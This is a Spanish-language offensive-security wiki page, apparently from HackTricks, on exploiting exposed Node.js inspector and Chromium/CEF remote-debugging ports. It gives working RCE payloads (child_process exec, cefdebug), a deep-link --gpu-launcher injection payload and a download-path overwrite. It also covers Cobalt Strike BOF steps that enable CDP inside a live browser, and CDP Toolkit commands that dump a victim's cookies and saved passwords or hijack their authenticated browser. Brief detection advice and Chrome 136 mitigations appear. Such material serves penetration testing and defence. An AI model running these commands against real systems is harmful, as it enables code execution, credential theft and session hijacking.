# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Abuso del inspector de Node/depuración de CEF

{{#include ../../banners/hacktricks-training.md}}

Entre los ejemplos prácticos históricos se incluyen el tutorial de Multimaster y el ataque al depurador de Visual Studio Code CVE-2019-1414; utilícelos como contexto específico de cada versión, en lugar de suponer que todos los objetivos actuales de Electron o Chromium exponen las mismas primitivas.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Información básica

[De la documentación](https://nodejs.org/learn/getting-started/debugging): Al iniciarse con la opción `--inspect`, un proceso de Node.js escucha a la espera de un cliente de depuración. De forma **predeterminada**, escucha en el host y el puerto **`127.0.0.1:9229`**. A cada proceso también se le asigna un **UUID** **único**.<sup>[[4]](#references)</sup>

Los clientes del inspector deben conocer e indicar la dirección del host, el puerto y el UUID para conectarse. Una URL completa tendrá un aspecto similar a `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Como el **depurador tiene acceso completo al entorno de ejecución de Node.js**, un actor malicioso que pueda conectarse a este puerto podría ejecutar código arbitrario en nombre del proceso de Node.js (**posible escalada de privilegios**).<sup>[[4]](#references)</sup>

Hay varias formas de iniciar un inspector:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Al iniciar un proceso inspeccionado, aparecerá algo parecido a esto:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Los procesos basados en **CEF** (**Chromium Embedded Framework**) pueden exponer un depurador con `--remote-debugging-port=9222`. Esto expone el navegador mediante el [**protocolo Chrome DevTools**](https://chromedevtools.github.io/devtools-protocol/) en lugar de un inspector de Node.js, por lo que, de forma predeterminada, las cargas útiles basadas en `process` de Node.js no son aplicables directamente.<sup>[[2]](#references)[[5]](#references)</sup>

Al iniciar un navegador en modo de depuración, aparecerá algo parecido a esto:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Enumerar y controlar un endpoint CDP

Los endpoints de descubrimiento HTTP distinguen el WebSocket del **navegador** de los WebSockets de cada **objetivo** (pestaña, proceso de trabajo, extensión, etc.). Consulte `/json/version` para obtener el endpoint del navegador y `/json/list` para los objetivos; luego se pueden controlar directamente los valores `webSocketDebuggerUrl` devueltos mediante mensajes similares a JSON-RPC de CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Por ejemplo, conéctese con `websocat "$BROWSER_WS"` y envíe `{"id":1,"method":"Target.getTargets"}` o `{"id":2,"method":"Storage.getCookies"}`. En un objetivo de página (`websocat "$PAGE_WS"`), `Runtime.evaluate` se ejecuta en ese proceso de renderizado y `Page.captureScreenshot` devuelve una captura de pantalla codificada en base64. `document.cookie` no puede revelar las cookies `HttpOnly`, mientras que `Storage.getCookies` solicita al navegador el almacén de cookies.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Navegadores, WebSockets y política del mismo origen <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Los sitios web abiertos en un navegador pueden realizar solicitudes WebSocket y HTTP conforme al modelo de seguridad del navegador. Se necesita una **conexión HTTP inicial** para **obtener un ID de sesión de depuración único**. La **política del mismo origen** **impide** que los sitios web puedan realizar **esta conexión HTTP**. Para ofrecer una protección adicional contra los [**ataques de DNS rebinding**](https://en.wikipedia.org/wiki/DNS_rebinding), Node.js verifica que los **encabezados «Host»** de la conexión especifiquen exactamente una **dirección IP** o **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Estas **medidas de seguridad evitan explotar el inspector** para ejecutar código **simplemente enviando una solicitud HTTP** (lo que podría hacerse explotando una vulnerabilidad SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Iniciar el inspector en procesos en ejecución

Puedes enviar la **señal SIGUSR1** a un proceso nodejs en ejecución para que **inicie el inspector** en el puerto predeterminado. Sin embargo, ten en cuenta que necesitas privilegios suficientes, así que esto podría concederte **acceso privilegiado a la información dentro del proceso** , pero no una escalada directa de privilegios.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Esto es útil en contenedores porque **detener el proceso e iniciar uno nuevo** con `--inspect` **no es una opción** , ya que el **contenedor** será **terminado** junto con el proceso.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Conectarse al inspector/depurador

Para conectarse a un **navegador basado en Chromium**, se puede acceder a las URL `chrome://inspect` o `edge://inspect` para Chrome o Edge, respectivamente. Al hacer clic en el botón Configure, hay que asegurarse de que el **host y el puerto de destino** aparezcan correctamente en la lista. La imagen muestra un ejemplo de ejecución remota de código (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Después aparecerá una URL para acceder al depurador, por ejemplo, ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Conectarse al inspector/depurador: Para conectarse a un navegador basado en Chromium,...](<../../images/image (674).png>)

Usando la **línea de comandos** , puedes conectarte a un depurador/inspector con:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

La herramienta [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) permite **encontrar inspectores** en ejecución local y **inyectar código** en ellos.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Ten en cuenta que **los exploits de RCE en NodeJS no funcionarán** si te conectas a un navegador mediante [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) (debes consultar la API para encontrar cosas interesantes que hacer con ella).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE en el depurador/inspector de NodeJS

> [!TIP]
> Si llegaste aquí buscando cómo obtener [**RCE a partir de un XSS en Electron, consulta esta página.**](../../desktop-application-security/electron-desktop-apps/index.html)

Algunas formas habituales de obtener **RCE** cuando puedes **conectarte** a un **inspector** de Node consisten en usar algo como esto (parece que esto **no funcionará en una conexión con el protocolo Chrome DevTools**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Cargas útiles del protocolo Chrome DevTools

Puedes consultar la API aquí: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
En esta sección solo enumeraré cosas interesantes que he visto que la gente ha utilizado para explotar este protocolo.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Restricción del perfil predeterminado en Chrome 136+

A partir de **Chrome 136**, Chrome ignora `--remote-debugging-port` y `--remote-debugging-pipe` cuando se dirigen al **directorio de datos predeterminado de Chrome**. El parámetro debe combinarse con un `--user-data-dir` no estándar, cuya clave de cifrado independiente y estado aislado del navegador impiden que la técnica sencilla basada en parámetros exponga el perfil autenticado habitual del usuario. No debe suponerse que esta restricción específica de Chrome también se aplica a versiones anteriores de Chrome, Chrome for Testing, aplicaciones Electron/CEF u otros derivados de Chromium sin verificarlo.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Por lo tanto, ver un proceso de Chrome activo iniciado solo con `--remote-debugging-port` **no** demuestra que CDP se haya activado. Confirma el puerto de escucha y `/json/version`, y determina qué perfil lo respalda realmente.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Inyección de parámetros mediante enlaces profundos

En el [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/), Rhino Security descubrió que una aplicación basada en CEF **registraba un UR**I personalizado en el sistema (workspaces://index.html) que recibía el URI completo y luego **iniciaba la aplicació**n basada en CEF con una configuración construida parcialmente a partir de ese URI.<sup>[[8]](#references)</sup>

Se descubrió que los parámetros del URI se decodificaban como URL y se usaban para iniciar la aplicación básica de CEF, lo que permitía a un usuario **inyectar** la opción **`--gpu-launcher`** en la **línea de comandos** y ejecutar cualquier cosa.<sup>[[8]](#references)</sup>

Así, una carga útil como esta:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Ejecutará calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Sobrescribir archivos

Cambia la carpeta donde se **guardarán los archivos descargados** y descarga un archivo para **sobrescribir** el **código fuente** de uso frecuente de la aplicación con tu **código malicioso**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE y exfiltración mediante WebDriver

STAR Labs demostró que los servicios WebDriver/CDP expuestos pueden permitir la lectura arbitraria de archivos y la ejecución remota de código (RCE); en algunas configuraciones, el DNS rebinding puede completar la cadena de explotación.<sup>[[9]](#references)</sup>

El servicio WebDriver de ChromeDriver es distinto de Chrome DevTools/CDP. Su [capacidad `goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) selecciona el ejecutable del navegador que se inicia para una sesión nueva. Si un usuario sin privilegios puede acceder a un servicio ChromeDriver que se ejecuta como root y enviar una sesión con una ruta al ejecutable controlada por él, ese inicio puede cruzar el límite de privilegios del servicio. Una respuesta vacía de `/sessions` no permite determinar si se pueden crear sesiones nuevas. Comprueba el propietario del proceso, la accesibilidad real del puerto de escucha, la autorización de sesiones, el acceso al ejecutable y las restricciones de seguridad antes de concluir que se puede usar esta vía; el nombre del proceso o el puerto habitual no bastan. [Las recomendaciones de seguridad de Google](https://developer.chrome.com/docs/chromedriver/security-considerations) indican que ChromeDriver debe ejecutarse con una cuenta sin privilegios. La enumeración pasiva no debería crear una sesión de WebDriver.

Para conocer otros casos históricos de automatización de navegadores y seguridad de Chromium, consulta el informe de Counter WebDriver y los problemas 773, 1742 y 1944 de Project Zero.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Activación de CDP dentro de un proceso de Chromium en ejecución

La restricción del perfil predeterminado de Chrome solo bloquea la vía de activación mediante la línea de comandos. Con acceso suficiente, como el mismo usuario, para manipular el proceso del navegador, el [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) original y [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) de Cobalt Strike invocan el método no exportado de Chromium `content::DevToolsAgentHost::StartRemoteDebuggingServer` dentro de la instancia de `chrome.exe` o `msedge.exe` que ya está en ejecución. Por lo tanto, el endpoint pertenece al perfil real y conserva sus pestañas, extensiones, cookies y estado de autenticación.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

En procesos x64 normales de Chrome/Edge, el BOF encuentra la ventana del navegador y `chrome.dll`/`msedge.dll` cargado, busca firmas enmascaradas en el PE remoto, asigna stubs y un bloque de contexto, reemplaza temporalmente el procedimiento de ventana, y despacha la llamada final en el **hilo de interfaz de usuario** del navegador. Las entradas de tiempo de ejecución pertinentes son `StartRemoteDebuggingServer`, `operator new` de Chromium, `TCPServerSocketFactory::CreateForHttpServer` y la vtable de la fábrica. La ejecución se detiene si alguna firma obligatoria no tiene una coincidencia única.<sup>[[15]](#references)[[16]](#references)</sup>

El BOF acepta un modo de navegador y un puerto opcional. Luego, su script auxiliar puede verificar el endpoint y recopilar cookies; `chrome-iso` es una vía independiente para el límite de aislamiento de procesos de Windows de Chrome.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

La vía `chrome-iso` solo usa identificadores con acceso limitado a consultas para el proceso aislado. Identifica el `chrome.dll` instalado cuyo tamaño de imagen PE coincide con el del proceso activo, resuelve símbolos de esa imagen local, y usa el despacho `WindowImpl` de Chromium, además de `WM_COPYDATA` sincrónico y un hook de User32 de una imagen existente, para llegar al hilo de interfaz de usuario.<sup>[[16]](#references)</sup>

> [!WARNING]
> Esta es una técnica de **manipulación del proceso del navegador posterior al compromiso** , no una forma de eludir la autenticación de red. Depende de la compilación, ya que los símbolos de C++ pertinentes no se exportan y pueden cambiar tras las actualizaciones del navegador.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Actualizar las firmas tras las actualizaciones del navegador

Usa la versión exacta de `chrome.dll` o `msedge.dll` instalada en el objetivo y su PDB correspondiente. `symchk.exe`, del SDK de Windows, descarga los símbolos; luego, los scripts del repositorio localizan `StartRemoteDebuggingServer`, derivan las entradas del asignador y de la fábrica de sockets, o validan todas las firmas integradas en el BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

No se debe sustituir un resultado sin coincidencias o con varias coincidencias por una dirección arbitraria. Si un patrón conocido de `operator new` o `CreateForHttpServer` ha cambiado demasiado como para crear una nueva máscara inicial, usa `pe_signature_finder.py` con el PDB para inspeccionar ese símbolo y derivar una secuencia de bytes que sea única en el módulo de destino.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Extracción del navegador autenticado con CDP Toolkit

Esta técnica no descifra sin conexión App-Bound Encryption (ABE) ni elimina la vinculación al dispositivo. En su lugar, trata al navegador legítimo como un **oráculo de descifrado y proxy de interacción autenticada**: `Storage.getCookies` solicita al navegador activo su almacén de cookies, mientras que los flujos de navegación y captura de pantalla mantienen las solicitudes, el almacenamiento, la autenticación empresarial y el comportamiento vinculado al dispositivo dentro del navegador existente de la víctima.<sup>[[17]](#references)[[18]](#references)</sup>

Tras enrutar el listener CDP de loopback a través del pivote del operador, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) puede enumerar y recopilar artefactos comunes.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` y `tabs screenshot` son principalmente envoltorios de `/json/version`, la lista de destinos, `Storage.getCookies` y `Page.captureScreenshot`. El historial, los marcadores, las extensiones y los metadatos de contraseñas requieren, en cambio, un destino WebUI temporal `chrome://`/`edge://`: el toolkit espera a que se renderice la interfaz, inspecciona su modelo o DOM, recopila el resultado y cierra el destino.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` va más allá: abre el origen real de los inicios de sesión guardados, enfoca un campo de credenciales, selecciona la sugerencia nativa de autocompletado mediante eventos de entrada CDP y lee los valores rellenados. El origen/puerto/ruta debe coincidir estrechamente con el ámbito de la contraseña guardada; el modo visible es la opción predeterminada fiable porque la ventana emergente de sugerencias es una interfaz nativa del navegador.<sup>[[17]](#references)[[18]](#references)</sup>

Para la interacción en directo, `browser-takeover screencast` transmite fotogramas y envía entradas a un destino real (incluidos los modos en segundo plano o fuera de pantalla). `browser-takeover proxy`, en cambio, acepta localmente HTTP y HTTPS `CONNECT` y realiza solicitudes ascendentes a través de destinos ocultos de Chrome, con la alternativa de usar pestañas en segundo plano cuando los destinos ocultos no están disponibles; esto conserva el contexto de red/autenticación de la víctima, pero es menos fiel para aplicaciones complejas del lado del cliente porque el navegador del operador renderiza el contenido devuelto.<sup>[[17]](#references)[[18]](#references)</sup>

Para la detección, no dependas únicamente de la telemetría de la línea de comandos `--remote-debugging-*`: correlaciona también los identificadores inusuales y las operaciones de memoria dirigidas a procesos del navegador (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, creación de subprocesos), inyección de DLL y sockets de escucha loopback inesperados propiedad de Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Pos-explotación

En un entorno real y **tras comprometer** un PC de usuario que utiliza un navegador basado en Chromium, una técnica histórica consistía en volver a iniciar el navegador con la depuración habilitada y reenviar el puerto loopback. Esto puede exponer el estado de navegación de la víctima en productos/versiones que aún aceptan el perfil seleccionado, pero Chrome 136+ no lo permitirá con su directorio de datos predeterminado.<sup>[[7]](#references)[[14]](#references)</sup>

A continuación se conserva el comando original para volver a iniciar el navegador en objetivos antiguos o específicos de una versión. El segundo comando es la forma admitida en las versiones actuales de Chrome, pero crea un perfil aislado en lugar de volver a abrir el estado autenticado habitual de la víctima.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Para conocer técnicas de relanzamiento de Chromium, extensiones y CDP específicas de macOS, consulta [Inyección de Chromium en macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [HackTheBox - Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - herramienta de inspección y explotación del depurador de CEF/Chromium](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: ejecución remota de código en Visual Studio Code mediante el depurador Chrome DevTools](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Guía de depuración de Node.js - Primeros pasos](https://nodejs.org/learn/getting-started/debugging)
- [5] [Protocolo de Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Informe de corCTF 2021 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Pos-explotación: abuso de la función de depuración de Chrome para observar y controlar sesiones de navegación de forma remota](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: ejecución remota de código en AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [¿Me hablas a mí? - RCE en WebDriver mediante suplantación de DNS y CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver - De bot a RCE](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Incidencia 773 de Google Project Zero (rastreador de errores de Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Incidencia 1742 de Google Project Zero (rastreador de errores de Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Incidencia 1944 de Google Project Zero (rastreador de errores de Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Cambios en la depuración remota para mejorar la seguridad - Chrome para desarrolladores](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Inyección de CDP en un navegador Edge en ejecución: análisis profundo de la instrumentación del navegador en tiempo de ejecución](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - El regreso del monstruo de las cookies](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
